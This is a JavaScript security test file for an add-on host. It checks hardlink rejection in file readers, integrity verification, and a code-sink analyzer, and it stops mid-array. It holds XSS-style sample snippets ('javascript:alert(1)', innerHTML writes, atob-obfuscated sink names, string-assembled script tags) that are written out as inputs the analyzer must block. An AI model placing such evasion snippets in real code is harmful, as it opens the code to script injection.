'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const http = require('node:http');
const crypto = require('node:crypto');
const acorn = require('acorn');

const REPO_ROOT = path.resolve(__dirname, '..', '..');

const {
  readFileScopeSnapshot,
  writeFileScopeSnapshot,
} = require('../../src/runtime/main/config-bridge');
const { readSettingsFileSnapshot } = require('../../src/runtime/main/settings-bridge');
const {
  loadTrustPolicyFile,
  readVerifiedRendererBundle,
  snapshotPluginBundleInMemory,
} = require('../../src/runtime/main/trust-verifier');
const { snapshotRendererBundleInMemory } = require('../../src/runtime/shared/renderer-bundle-snapshot');
const {
  loadTrustedSourcesPolicy,
  verifyDownloadedAssetIntegrity,
} = require('../../src/runtime/main/trusted-asset-verifier');
const { createElectronTrustPolicyPort } = require('../../src/adapters/electron/trust-policy-store');
const { isPluginEnabledInConfig } = require('../../src/adapters/electron/config-reader');
const { readReconcileState } = require('../../src/adapters/electron/update-reconciler');
const { readDistRuntimeBuildInfo } = require('../../src/adapters/electron/electron-host-lifecycle-port');
const { verifyDistRuntimeTreeIntegrity } = require('../../src/runtime/main/host-self-updater');
const { loadRawManifestsFromDir } = require('../../src/runtime/main/init-main');
const { createLoopbackPortAllocator } = require('../../src/runtime/main/loopback-port-allocator');
const {
  createHostAdminService,
  readRemotePreferencesFile,
  readHostPreferencesFile,
  readHostCliMetaFile,
  readRemoteBundleStatus,
} = require('../../src/runtime/main/host-admin-service');
const { createUpdateManager } = require('../../src/runtime/main/update-manager');
const { createNetFetchBroker } = require('../../src/runtime/main/net-fetch-broker');

const { createSlotManager } = require('../../src/runtime/renderer/slot-manager');
const { createToastAndDialogManager } = require('../../src/runtime/renderer/toast-manager');
const { createStatusItemRegistry } = require('../../src/runtime/renderer/status-item-registry');
const {
  HOST_BRIDGE_PORT_REQUIRED_METHODS,
  wrapHostBridgePort,
} = require('../../src/runtime/renderer/host-bridge-port');
const { createRendererKernel } = require('../../src/runtime/renderer/kernel');
const { createHostSettingsUi } = require('../../src/runtime/renderer/host-settings-ui');
const { createStorageV3 } = require('../../src/runtime/renderer/storage-v3');

const {
  PAIRING_CODE_PREFIX,
  parsePairingCode,
  detectChromeLocalStorage,
  copyArrayOwn,
  toNullProtoJsonSafe,
  hasDangerousProtoKey,
  createRemoteHostTransport,
} = require('../../src/adapters/remote-web/remote-host-transport');
const { createRemoteHostBridge } = require('../../src/adapters/remote-web/remote-host-bridge');
const domGuardMod = require('../../src/adapters/remote-web/dom-guard');
const { hasForbiddenUrlScheme, createElementSafe } = domGuardMod;
const originGuardMod = require('../../src/adapters/remote-web/origin-guard');
const { bootRemoteWebHost, registerAddon } = require('../../src/adapters/remote-web/remote-bootstrap');
const { ANTIGRAVITY_REMOTE_WEB_PROFILE } = require('../../src/profiles/antigravity-remote-web');
const { ANTIGRAVITY_HOST_PROFILE } = require('../../src/profiles/antigravity');

const { compileSchemaValidator } = require('../../src/core/json-schema-validator');
const netPolicyMod = require('../../src/core/net-policy');
const {
  sanitizeNetHeaders,
  validateNetPermissions,
  isPrivateOrReservedIp,
  isPublicFqdnHost,
} = netPolicyMod;
const secretsPolicyMod = require('../../src/core/secrets-policy');
const { findPlaintextSecretInObject } = secretsPolicyMod;
const { safeJsonStringify } = require('../../src/core/primordial-json');
const { redactSensitiveText } = require('../../src/core/text-redactor');
const {
  acquireExclusiveLockDetailed,
  releaseExclusiveLock,
} = require('../../src/adapters/fs-lock-atomic');
const { normalizeHostDiagnostic } = require('../../src/core/diagnostic-normalizer');
const { isRegisteredDiagnosticCode } = require('../../src/core/diagnostic-code-allowlist');
const {
  isValidPortPluginId,
  sanitizePublicLeaseView,
} = require('../../src/core/port-allocation-policy');
const manifestValidatorMod = require('../../src/core/manifest-validator');
const trustPolicyPortMod = require('../../src/core/trust-policy-port');
const updateSurvivalPortMod = require('../../src/core/update-survival-port');
const {
  validateServiceName,
  isCallerAllowed,
  validateServicePermissions,
} = require('../../src/core/service-bus-policy');
const uiSchemaValidatorMod = require('../../src/core/ui-schema-validator');
const { validateUiCondition, evaluateUiCondition } = uiSchemaValidatorMod;
const safeJsonMod = require('../../src/runtime/shared/safe-json');
const domainEnums = require('../../src/core/domain-enums');

const { analyzeEstreeProgram } = require('../../packages/sdk/src/js-sink-analyzer');
const { scanUnsafeSinksAst } = require('../../packages/sdk/bin/ag-addon');
const {
  verifyRemoteBundleAst,
  normalizeUpdateBaseUrl,
  normalizeHostLibUrl,
} = require('../../scripts/build-remote');
const { buildHubFiles } = require('../../scripts/build-hub');
const { scanSolidZero } = require('../../scripts/check-solid-zero');
const { veridgerCase, veridgerKind } = require('@jaeseongs95/veridger-test-adapter/veridger-sdk.js');
veridgerKind('SEC');

function makeTmpDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function rmSafe(dir) {
  try {
    fs.rmSync(dir, { recursive: true, force: true, maxRetries: 4, retryDelay: 25 });
  } catch (rmErr) { if (rmErr && !['ENOENT', 'EBUSY', 'EPERM'].includes(rmErr.code)) throw rmErr; }
}

function createHardlinkFsStub(baseFs = fs, nlink = 2) {
  return {
    ...baseFs,
    fstatSync(fd, opts) {
      const real = baseFs.fstatSync(fd, opts);
      return {
        isFile: () => real.isFile(),
        isDirectory: () => real.isDirectory(),
        isSymbolicLink: () => false,
        dev: real.dev,
        ino: real.ino,
        size: real.size,
        nlink: opts && opts.bigint ? BigInt(nlink) : nlink,
        mtimeMs: real.mtimeMs,
      };
    },
  };
}

function makeMinimalDom() {
  const makeNode = (tag) => {
    const attrs = new Map();
    const listeners = new Map();
    const children = [];
    const node = {
      nodeType: 1,
      tagName: String(tag || 'div').toUpperCase(),
      parentNode: null,
      get parentElement() {
        return node.parentNode && node.parentNode.nodeType === 1 ? node.parentNode : null;
      },
      childNodes: children,
      get children() {
        return children;
      },
      get firstChild() {
        return children[0] || null;
      },
      className: '',
      id: '',
      textContent: '',
      style: {},
      isConnected: true,
      shadowRoot: null,
      focusedCount: 0,
      scrolledCount: 0,
      setAttribute(k, v) {
        const key = String(k);
        const val = String(v);
        attrs.set(key, val);
        if (key === 'id') node.id = val;
        if (key === 'class') node.className = val;
      },
      getAttribute(k) {
        return attrs.has(String(k)) ? attrs.get(String(k)) : null;
      },
      hasAttribute(k) {
        return attrs.has(String(k));
      },
      removeAttribute(k) {
        attrs.delete(String(k));
      },
      appendChild(child) {
        if (child && child.parentNode && Array.isArray(child.parentNode.childNodes)) {
          const idx = child.parentNode.childNodes.indexOf(child);
          if (idx >= 0) child.parentNode.childNodes.splice(idx, 1);
        }
        child.parentNode = node;
        children.push(child);
        return child;
      },
      insertBefore(child, refNode) {
        if (child && child.parentNode && Array.isArray(child.parentNode.childNodes)) {
          const oldIdx = child.parentNode.childNodes.indexOf(child);
          if (oldIdx >= 0) child.parentNode.childNodes.splice(oldIdx, 1);
        }
        child.parentNode = node;
        const idx = refNode ? children.indexOf(refNode) : -1;
        if (idx >= 0) children.splice(idx, 0, child);
        else children.push(child);
        return child;
      },
      contains(target) {
        let cur = target;
        while (cur) {
          if (cur === node) return true;
          cur = cur.parentNode;
        }
        return false;
      },
      matches(selector) {
        const parts = String(selector || '').split(',').map((s) => s.trim()).filter(Boolean);
        for (const p of parts) {
          const attrEq = /^\[([^=\]]+)="([^"]*)"\]$/.exec(p);
          if (attrEq) {
            if (node.getAttribute(attrEq[1]) === attrEq[2]) return true;
          } else if (p.startsWith('[') && p.endsWith(']')) {
            if (node.hasAttribute(p.slice(1, -1))) return true;
          } else if (p.startsWith('.')) {
            if (String(node.className || '').split(/\s+/).includes(p.slice(1))) return true;
          } else if (p.toUpperCase() === node.tagName) {
            return true;
          }
        }
        return false;
      },
      closest(selector) {
        let cur = node;
        while (cur && cur.nodeType === 1) {
          if (cur.matches(selector)) return cur;
          cur = cur.parentElement;
        }
        return null;
      },
      cloneNode(deep) {
        const copy = makeNode(node.tagName.toLowerCase());
        copy.className = node.className;
        copy.textContent = node.textContent;
        for (const [k, v] of attrs.entries()) copy.setAttribute(k, v);
        if (deep) {
          for (const c of children) copy.appendChild(c.cloneNode(true));
        }
        return copy;
      },
      removeChild(child) {
        const idx = children.indexOf(child);
        if (idx >= 0) {
          children.splice(idx, 1);
          child.parentNode = null;
        }
        return child;
      },
      remove() {
        if (node.parentNode) node.parentNode.removeChild(node);
      },
      attachShadow(init) {
        const mode = init && init.mode === 'closed' ? 'closed' : 'open';
        const sr = makeNode('#shadow-root');
        sr.mode = mode;
        sr.host = node;
        node.shadowRoot = mode === 'open' ? sr : null;
        return sr;
      },
      addEventListener(type, fn) {
        if (!listeners.has(type)) listeners.set(type, new Set());
        listeners.get(type).add(fn);
      },
      removeEventListener(type, fn) {
        const s = listeners.get(type);
        if (s) s.delete(fn);
      },
      focus() {
        node.focusedCount += 1;
      },
      scrollIntoView() {
        node.scrolledCount += 1;
      },
      querySelector(sel) {
        const all = [];
        const walk = (n) => {
          for (const c of n.childNodes || []) {
            all.push(c);
            walk(c);
          }
        };
        walk(node);
        const attrEq = /^\[([^=\]]+)="([^"]*)"\]$/.exec(sel);
        if (attrEq) return all.find((x) => x.getAttribute(attrEq[1]) === attrEq[2]) || null;
        if (sel.startsWith('#')) return all.find((x) => x.id === sel.slice(1)) || null;
        if (sel.startsWith('.')) {
          const cls = sel.slice(1);
          return all.find((x) => String(x.className || '').split(/\s+/).includes(cls)) || null;
        }
        return all.find((x) => x.tagName === sel.toUpperCase()) || null;
      },
      querySelectorAll(sel) {
        const res = [];
        const walk = (n) => {
          for (const c of n.childNodes || []) {
            if (sel === '*' || c.matches(sel)) res.push(c);
            walk(c);
          }
        };
        walk(node);
        return res;
      },
    };
    return node;
  };
  const docEl = makeNode('html');
  const head = makeNode('head');
  const body = makeNode('body');
  docEl.appendChild(head);
  docEl.appendChild(body);
  const doc = {
    documentElement: docEl,
    head,
    body,
    createElement: (tag) => makeNode(tag),
    createTextNode: (text) => ({
      nodeType: 3,
      tagName: '#TEXT',
      parentNode: null,
      textContent: String(text == null ? '' : text),
      cloneNode() {
        return { nodeType: 3, tagName: '#TEXT', parentNode: null, textContent: this.textContent };
      },
    }),
    querySelector: (sel) => docEl.querySelector(sel),
    querySelectorAll: (sel) => docEl.querySelectorAll(sel),
    addEventListener() {},
    removeEventListener() {},
  };
  const win = {
    location: { href: 'https://antigravity.google.com/workspace', origin: 'https://antigravity.google.com' },
    document: doc,
    addEventListener() {},
    removeEventListener() {},
    matchMedia() {
      return { matches: true, addEventListener() {}, removeEventListener() {} };
    },
    getComputedStyle() {
      return { backgroundColor: 'rgb(20, 22, 26)', color: 'rgb(240, 244, 248)' };
    },
  };
  return { doc, win, body, head };
}

function relativeLuminance(hex) {
  const clean = hex.replace(/^#/, '');
  const full = clean.length === 3 ? clean.split('').map((c) => c + c).join('') : clean;
  const r = parseInt(full.slice(0, 2), 16) / 255;
  const g = parseInt(full.slice(2, 4), 16) / 255;
  const b = parseInt(full.slice(4, 6), 16) / 255;
  const lin = (c) => (c <= 0.03928 ? c / 12.92 : Math.pow((c + 0.055) / 1.055, 2.4));
  return 0.2126 * lin(r) + 0.7152 * lin(g) + 0.0722 * lin(b);
}

function contrastRatio(hexA, hexB) {
  const l1 = relativeLuminance(hexA);
  const l2 = relativeLuminance(hexB);
  const hi = Math.max(l1, l2);
  const lo = Math.min(l1, l2);
  return (hi + 0.05) / (lo + 0.05);
}

// ---------------------------------------------------------------------------
// 1. Unconditional fsImpl hardlink rejection for config-bridge & settings-bridge
// ---------------------------------------------------------------------------
test('config-bridge & settings-bridge reject hardlinks unconditionally via fsImpl fstatSync stub', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0138', () => {
  const tmp = makeTmpDir('extenra-hardlink-stub-');
  try {
    const cfgFile = path.join(tmp, 'config-target.json');
    const setFile = path.join(tmp, 'settings-target.json');
    fs.writeFileSync(cfgFile, JSON.stringify({ ok: true }), 'utf8');
    fs.writeFileSync(setFile, JSON.stringify({ theme: 'dark' }), 'utf8');

    const hardlinkFs = createHardlinkFsStub(fs, 2);

    const cfgSnap = readFileScopeSnapshot(
      'sample-scope',
      {
        kind: 'file',
        path: cfgFile,
        allowedDirs: [tmp],
        maxBytes: 65536,
        ancestorSymlinkDepth: 1,
      },
      65536,
      { reservedKeys: new Set(), fsImpl: hardlinkFs }
    );
    assert.equal(cfgSnap.ok, false);
    assert.equal(cfgSnap.reason, 'ERR_CONFIG_HARDLINK_FORBIDDEN');

    const setSnap = readSettingsFileSnapshot(
      tmp,
      {
        fileName: 'settings-target.json',
        maxBytes: 65536,
      },
      { reservedFilePaths: [], fsImpl: hardlinkFs }
    );
    assert.equal(setSnap.status, 'error');
    assert.equal(setSnap.reason, 'ERR_SETTINGS_HARDLINK_FORBIDDEN');

    // Control: nlink === 1 passes cleanly through the same fsImpl path
    const singleLinkFs = createHardlinkFsStub(fs, 1);
    const cfgOk = readFileScopeSnapshot(
      'sample-scope',
      {
        kind: 'file',
        path: cfgFile,
        allowedDirs: [tmp],
        maxBytes: 65536,
        ancestorSymlinkDepth: 1,
      },
      65536,
      { reservedKeys: new Set(), fsImpl: singleLinkFs }
    );
    assert.equal(cfgOk.ok, true);
    assert.deepEqual(cfgOk.data, { ok: true });

    const setOk = readSettingsFileSnapshot(
      tmp,
      {
        fileName: 'settings-target.json',
        maxBytes: 65536,
      },
      { reservedFilePaths: [], fsImpl: singleLinkFs }
    );
    assert.equal(setOk.status, 'ok');
    assert.deepEqual(setOk.data, { theme: 'dark' });
  } finally {
    rmSafe(tmp);
  }
}));

// ---------------------------------------------------------------------------
// 2. Sibling Main/Electron security-boundary modules reject nlink > 1 hardlinks
// ---------------------------------------------------------------------------
test('Main/Electron security-boundary readers reject hardlinked files (nlink > 1)', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0139', async () => {
  const tmp = makeTmpDir('extenra-sibling-hardlink-');
  try {
    // (a) trust-verifier: loadTrustPolicyFile & readVerifiedRendererScript
    const tpPath = path.join(tmp, 'trust-policy.json');
    const tpLink = path.join(tmp, 'trust-policy-link.json');
    fs.writeFileSync(tpPath, JSON.stringify({ schemaVersion: 2, approved: {} }), 'utf8');
    fs.linkSync(tpPath, tpLink);
    const tpRes = loadTrustPolicyFile(tpLink);
    assert.equal(tpRes.ok, false);
    assert.equal(tpRes.reason, 'ERR_TRUST_POLICY_SYMLINK_OR_NON_FILE');

    const renGoodPlugDir = path.join(tmp, 'hl-plugin-good');
    fs.mkdirSync(path.join(renGoodPlugDir, 'src'), { recursive: true });
    const renGoodPath = path.join(renGoodPlugDir, 'src', 'index.js');
    fs.writeFileSync(renGoodPath, 'module.exports = function() { console.log("ok"); };\n', 'utf8');
    const renBundleSpec = { rootDir: 'src', entryFile: 'index.js', format: 'cjs' };
    const renGoodSha = snapshotRendererBundleInMemory(renGoodPlugDir, renBundleSpec).bundleSha256;
    const renManifest = {
      schemaVersion: 4,
      pluginId: 'hl-plugin',
      displayName: 'HL Plugin',
      version: '1.0.0',
      trustLevel: 'trusted',
      capabilities: ['renderer'],
      entry: { rendererBundle: renBundleSpec },
      uiSlots: [],
    };
    const renPolicy = {
      schemaVersion: 2,
      approved: { 'hl-plugin': { rendererMode: 'bundle', rendererBundleSha256: renGoodSha } },
    };
    // Positive control: genuine nlink=1 bundle passes with exact SHA-256
    const renGoodRes = readVerifiedRendererBundle(renGoodPlugDir, renManifest, renPolicy);
    assert.equal(renGoodRes.ok, true, `Expected positive nlink=1 renderer bundle to succeed, got ${renGoodRes.reason}`);
    assert.equal(renGoodRes.bundleSha256, renGoodSha);

    const renBadPlugDir = path.join(tmp, 'hl-plugin-bad');
    fs.mkdirSync(path.join(renBadPlugDir, 'src'), { recursive: true });
    const renPath = path.join(tmp, 'renderer.js');
    const renLink = path.join(renBadPlugDir, 'src', 'index.js');
    fs.writeFileSync(renPath, 'module.exports = function() { console.log("ok"); };\n', 'utf8');
    fs.linkSync(renPath, renLink);
    const renRes = readVerifiedRendererBundle(renBadPlugDir, renManifest, renPolicy);
    assert.equal(renRes.ok, false);
    assert.equal(renRes.reason, 'ERR_BUNDLE_SYMLINK_ESCAPE');

    const bundleDir = path.join(tmp, 'bundle-hl');
    fs.mkdirSync(bundleDir, { recursive: true });
    fs.linkSync(renPath, path.join(bundleDir, 'hook.js'));
    assert.throws(() => snapshotPluginBundleInMemory(bundleDir), /ERR_BUNDLE_SYMLINK_ESCAPE/);

    // (b) trusted-asset-verifier: loadTrustedSourcesPolicy & verifyDownloadedAssetIntegrity
    const tsGoodPath = path.join(tmp, 'trusted-sources-good.json');
    fs.writeFileSync(tsGoodPath, JSON.stringify({ schemaVersion: 1, trustedOwners: ['example'], trustedRepos: [] }), 'utf8');
    assert.equal(loadTrustedSourcesPolicy(tsGoodPath).ok, true);

    const tsPath = path.join(tmp, 'trusted-sources.json');
    const tsLink = path.join(tmp, 'trusted-sources-link.json');
    fs.writeFileSync(tsPath, JSON.stringify({ schemaVersion: 1, trustedOwners: ['example'], trustedRepos: [] }), 'utf8');
    fs.linkSync(tsPath, tsLink);
    const tsRes = loadTrustedSourcesPolicy(tsLink);
    assert.equal(tsRes.ok, false);
    assert.match(String(tsRes.reason || ''), /HARDLINK|READ_FAILED|SYMLINK/);

    // verifyDownloadedAssetIntegrity positive control + mismatch rejection (real buffer API signature)
    const assetBuf = Buffer.from('asset-bytes', 'utf8');
    const assetSha = crypto.createHash('sha256').update(assetBuf).digest('hex');
    const checksumsMap = new Map([['asset.tar.gz', assetSha]]);
    const dlGood = verifyDownloadedAssetIntegrity({
      assetName: 'asset.tar.gz',
      buffer: assetBuf,
      checksumsMap,
      requireInChecksums: true,
      releaseAsset: { digest: `sha256:${assetSha}` },
    });
    assert.equal(dlGood.ok, true);
    const dlBad = verifyDownloadedAssetIntegrity({
      assetName: 'asset.tar.gz',
      buffer: Buffer.from('tampered-bytes', 'utf8'),
      checksumsMap,
      requireInChecksums: true,
      releaseAsset: { digest: `sha256:${assetSha}` },
    });
    assert.equal(dlBad.ok, false);
    assert.match(String(dlBad.reason || ''), /ERR_ASSET_DIGEST_MISMATCH|ERR_ASSET_CHECKSUM_MISMATCH/);

    // (b2) Sibling Main/Electron boundaries reject nlink>1 hardlinks (config-reader, init-main, host-self-updater, update-reconciler, lifecycle-port, host-admin-service)
    const cfgGood = path.join(tmp, 'config-good.json');
    fs.writeFileSync(cfgGood, JSON.stringify({ plugins: { 'demo-p': { enabled: true } } }), 'utf8');
    assert.equal(isPluginEnabledInConfig(cfgGood, 'demo-p'), true);
    const cfgOrig = path.join(tmp, 'config-orig.json');
    const cfgLink = path.join(tmp, 'config-link.json');
    fs.writeFileSync(cfgOrig, JSON.stringify({ plugins: { 'demo-p': { enabled: true } } }), 'utf8');
    fs.linkSync(cfgOrig, cfgLink);
    assert.equal(isPluginEnabledInConfig(cfgLink, 'demo-p'), false);

    const addonsDirHl = path.join(tmp, 'addons-hl');
    fs.mkdirSync(addonsDirHl, { recursive: true });
    const extManifest = path.join(tmp, 'external-manifest.json');
    const linkedManifest = path.join(addonsDirHl, 'hl-plugin.json');
    fs.writeFileSync(extManifest, JSON.stringify(renManifest), 'utf8');
    fs.linkSync(extManifest, linkedManifest);
    assert.equal(loadRawManifestsFromDir(addonsDirHl).length, 0);

    // host-admin-service must NOT fall back to loadRawManifests when candidate manifest is hardlinked
    const adminSvc = createHostAdminService({
      addonsDir: addonsDirHl,
      pluginsRootDir: tmp,
      trustPolicyPath: path.join(tmp, 'admin-trust-policy.json'),
      loadRawManifests: () => [{ source: linkedManifest, manifest: renManifest }],
    });
    const approveHl = await adminSvc.approveAddonTrust('hl-plugin', { expectedRendererBundleSha256: renGoodSha });
    assert.equal(approveHl.ok, false);

    const recOrig = path.join(tmp, 'reconcile-orig.json');
    const recLink = path.join(tmp, 'reconcile-link.json');
    fs.writeFileSync(recOrig, JSON.stringify({ schemaVersion: 1, lastSuccess: { asarSha256: 'a'.repeat(64) } }), 'utf8');
    fs.linkSync(recOrig, recLink);
    assert.equal(readReconcileState(recLink).lastSuccess, null);

    const rtDir = path.join(tmp, 'dist-rt-hl');
    fs.mkdirSync(rtDir, { recursive: true });
    const bmOrig = path.join(tmp, 'bm-orig.json');
    const bmLink = path.join(rtDir, 'build-manifest.json');
    fs.writeFileSync(bmOrig, JSON.stringify({ buildSha8: '1234abcd', buildSha256: 'a'.repeat(64), files: {} }), 'utf8');
    fs.linkSync(bmOrig, bmLink);
    assert.equal(readDistRuntimeBuildInfo(rtDir), null);
    assert.equal(verifyDistRuntimeTreeIntegrity(rtDir).ok, false);

    // (c) trust-policy-store
    const storeDir = path.join(tmp, 'store');
    fs.mkdirSync(storeDir, { recursive: true });
    const storePolicy = path.join(storeDir, 'trust-policy.json');
    const storePolicyOther = path.join(tmp, 'trust-policy-other.json');
    fs.writeFileSync(storePolicyOther, JSON.stringify({ schemaVersion: 2, approved: {} }), 'utf8');
    fs.linkSync(storePolicyOther, storePolicy);
    const tpPort = createElectronTrustPolicyPort();
    const readStoreRes = tpPort.loadPolicy({
      paths: {
        HOST_DATA_DIR: storeDir,
        TRUST_POLICY_PATH: storePolicy,
        PLUGINS_ROOT_DIR: path.join(tmp, 'plugins'),
        ADDONS_DIR: path.join(tmp, 'addons.d'),
      },
    });
    assert.equal(readStoreRes.ok, false);

    // (d) host-admin-service: remote-preferences, host-preferences, host-cli, remote bundle status
    const rpPath = path.join(tmp, 'remote-preferences.json');
    const rpLink = path.join(tmp, 'remote-preferences-link.json');
    fs.writeFileSync(rpPath, JSON.stringify({ schemaVersion: 1, addons: {} }), 'utf8');
    fs.linkSync(rpPath, rpLink);
    assert.equal(readRemotePreferencesFile(rpLink).ok, false);

    const hpPath = path.join(tmp, 'host-preferences.json');
    const hpLink = path.join(tmp, 'host-preferences-link.json');
    fs.writeFileSync(hpPath, JSON.stringify({ schemaVersion: 1, locale: 'en' }), 'utf8');
    fs.linkSync(hpPath, hpLink);
    assert.equal(readHostPreferencesFile(hpLink).ok, false);

    const cliPath = path.join(tmp, 'host-cli.json');
    const cliLink = path.join(tmp, 'host-cli-link.json');
    fs.writeFileSync(cliPath, JSON.stringify({ cliBinPath: 'node' }), 'utf8');
    fs.linkSync(cliPath, cliLink);
    assert.equal(readHostCliMetaFile(cliLink).ok, false);

    const rbDir = path.join(tmp, 'remote-dist');
    fs.mkdirSync(rbDir, { recursive: true });
    const bmSrc = path.join(tmp, 'bm-src.json');
    fs.writeFileSync(bmSrc, JSON.stringify({ hostVersion: '5.0.1', bundleMode: 'packed', addons: [] }), 'utf8');
    fs.linkSync(bmSrc, path.join(rbDir, 'build-manifest.json'));
    const rbStatus = readRemoteBundleStatus(rbDir);
    assert.equal(rbStatus.built, false);

    // (e) update-manager: plugin-sources.json hardlink rejected
    const umDir = path.join(tmp, 'um');
    fs.mkdirSync(umDir, { recursive: true });
    const psSrc = path.join(tmp, 'plugin-sources-src.json');
    fs.writeFileSync(psSrc, JSON.stringify({ schemaVersion: 1, plugins: {} }), 'utf8');
    fs.linkSync(psSrc, path.join(umDir, 'plugin-sources.json'));
    const um = createUpdateManager({
      hostDataDir: umDir,
      hostVersion: '5.0.1',
      pluginsRootDir: path.join(tmp, 'plugins'),
      addonsDir: path.join(tmp, 'addons.d'),
      trustPolicyPath: path.join(umDir, 'trust-policy.json'),
    });
    const psRes = um.getPluginSources();
    assert.equal(psRes.ok, false);
    um.dispose();

    // (f) loopback-port-allocator: hardlinked port-allocations.json fails closed
    const allocDir = path.join(tmp, 'alloc');
    fs.mkdirSync(allocDir, { recursive: true });
    const allocSrc = path.join(tmp, 'alloc-src.json');
    fs.writeFileSync(allocSrc, JSON.stringify({ allocations: {} }), 'utf8');
    fs.linkSync(allocSrc, path.join(allocDir, 'port-allocations.json'));
    const allocator = createLoopbackPortAllocator({
      hostDataDir: allocDir,
      pluginsRootDir: path.join(tmp, 'plugins'),
      probePortFn: async (p) => ({ ok: true, port: p || 49311 }),
    });
    try {
      const allocRes = await allocator.allocateForPlugin(
        { pluginId: 'hl-alloc', allowLoopback: true, localLoopback: ['api'] },
        'api'
      );
      assert.equal(allocRes.ok, false);
      assert.match(String(allocRes.reason || ''), /HARDLINK|READ_FAILED|NON_REGULAR/);
    } finally {
      await allocator.dispose();
    }
  } finally {
    rmSafe(tmp);
  }
}));

// ---------------------------------------------------------------------------
// 3. verifyRemoteBundleAst & js-sink-analyzer security + performance regressions
// ---------------------------------------------------------------------------
test('verifyRemoteBundleAst blocks direct sinks by default and allows host bundles explicitly', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0140', () => {
  const directSinks = [
    'eval("1+1");',
    'new Function("return 1")();',
    'el.innerHTML = "<b>x</b>";',
    'el.outerHTML = "<b>x</b>";',
    'el.insertAdjacentHTML("beforeend", "<b>x</b>");',
    'document.write("x");',
    'document.writeln("x");',
    'setTimeout("alert(1)", 0);',
    'setInterval("alert(1)", 0);',
    'new Worker("blob:x");',
    'document.createElement("script");',
    'Reflect.construct(Function, ["return 1"]);',
    // Payloads caught ONLY by the canonical analyzeEstreeProgram(ast) integration (not the shallow walker)
    'location.href = "javascript:alert(1)";',
    'navigator.serviceWorker.register("/sw.js");',
    'el[atob("aW5uZXJIVE1M")] = x;',
    'function run(x) { setTimeout(x.toString(), 0); }',
  ];
  for (const snippet of directSinks) {
    const res = verifyRemoteBundleAst(snippet);
    assert.equal(res.ok, false, `Expected direct sink to be blocked: ${snippet}`);
    assert.ok(res.violations.length > 0);
  }
  const safeAddon = 'const msg = "hello"; console.log(msg);';
  assert.equal(verifyRemoteBundleAst(safeAddon).ok, true);
  // Explicit host-bundle mode permits Function.prototype.call primordial binding
  const hostPrimordial = 'const _call = Function.prototype.call; void _call;';
  assert.equal(verifyRemoteBundleAst(hostPrimordial, { isHostBundle: true }).ok, true);

  // scanSolidZero(rootDir) scans the passed rootDir and catches forbidden vendor domain literals
  const solidTmp = makeTmpDir('extenra-solid-neg-');
  try {
    const coreDir = path.join(solidTmp, 'src', 'core');
    fs.mkdirSync(coreDir, { recursive: true });
    fs.writeFileSync(path.join(coreDir, 'clean.js'), "'use strict';\nmodule.exports = { ok: true };\n", 'utf8');
    const cleanRes = scanSolidZero(solidTmp);
    assert.equal(cleanRes.ok, true);
    assert.equal(cleanRes.checkedFiles, 1);

    const badHost = ['antigravity', 'google', 'com'].join('.');
    fs.writeFileSync(path.join(coreDir, 'leak.js'), `const u = "https://${badHost}/app";\n`, 'utf8');
    const badRes = scanSolidZero(solidTmp);
    assert.equal(badRes.ok, false);
    assert.equal(badRes.violations.some((v) => v.rule === 'VENDOR_DOMAIN'), true);
  } finally {
    rmSafe(solidTmp);
  }
}));

test('js-sink-analyzer catches non-static string timers, deep object/class folds, and stays bounded under load', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0141', () => {
  const parseAndScan = (src) => {
    const ast = acorn.parse(src, { ecmaVersion: 'latest', sourceType: 'script' });
    return analyzeEstreeProgram(ast);
  };

  // Non-static receiver string-producing timers
  const timerSamples = [
    'function f(x) { setTimeout(x.toString(), 0); }',
    'function f(arr) { setInterval(arr.join(""), 0); }',
    'function f(s) { setTimeout(s.trim(), 0); }',
    'function f(s) { setInterval(s.slice(0), 0); }',
  ];
  for (const code of timerSamples) {
    const res = parseAndScan(code);
    assert.equal(res.ok, false, `Expected non-static string timer violation for: ${code}`);
    assert.ok(res.violations.length > 0);
  }
  assert.equal(parseAndScan('setTimeout(() => {}, 0);').ok, true);

  // 7-level nested object + class getter + Set spread + reduceRight
  const nestedObj = `
    const a = { l1: { l2: { l3: { l4: { l5: { l6: { l7: "innerHTML" } } } } } } };
    el[a.l1.l2.l3.l4.l5.l6.l7] = "x";
  `;
  assert.equal(parseAndScan(nestedObj).ok, false);

  const classGetter = `
    class Box {
      ["fi" + "eld"] = "innerHTML";
      constructor(arg) { this.k = arg; }
      get prop() { return this.k; }
      getSink() { return "outerHTML"; }
    }
    const b = new Box("inner" + "HTML");
    el[b.prop] = "x";
    el[b.field] = "x";
    el[b.getSink()] = "x";
  `;
  assert.equal(parseAndScan(classGetter).ok, false);

  const setSpread = `
    const s = new Set(["scr"]);
    s.add("ipt");
    const tag = [...s].reduceRight((acc, cur) => cur + acc, "");
    document.createElement(tag);
  `;
  assert.equal(parseAndScan(setSpread).ok, false);

  // Over-128-statement function triggers statement budget overflow -> FOLD_OVERFLOW fail-closed
  const padStmts = Array.from({ length: 135 }, (_, i) => `const p${i} = ${i};`).join('\n');
  const paddedFn = `
    function padded() {
      ${padStmts}
      return "innerHTML";
    }
    el[padded()] = "x";
  `;
  assert.equal(parseAndScan(paddedFn).ok, false);

  // Determinism & termination: test-host.js full scan & cyclic graph complete cleanly without false positives
  const testHostSrc = fs.readFileSync(path.join(REPO_ROOT, 'packages', 'sdk', 'src', 'test-host.js'), 'utf8');
  const testHostAst = acorn.parse(testHostSrc, { ecmaVersion: 'latest', sourceType: 'script' });
  const hostScan = analyzeEstreeProgram(testHostAst);
  assert.equal(hostScan.ok, true);

  // Map.clear()/delete() keep iteration/order/spread/copy fail-closed while preserving map.get() precision
  const mapAttackCases = [
    `const m = new Map([['a', 'inn'], ['b', 'er'], ['c', 'HTML']]); m.delete('b'); el[[...m.values()].join('')] = 'x';`,
    `const m = new Map([['a', 'scr'], ['b', 'ipt']]); m.clear(); const t = [...m].map((e) => e[1]).join(''); document.createElement(t);`,
    `const m = new Map([['a', 'scr'], ['b', 'ipt']]); m.delete('a'); document.createElement(Array.from(m.values()).join(''));`,
    `const m = new Map([['href', 'javascript:alert(1)']]); m.delete('x'); Object.assign(el, Object.fromEntries(m));`,
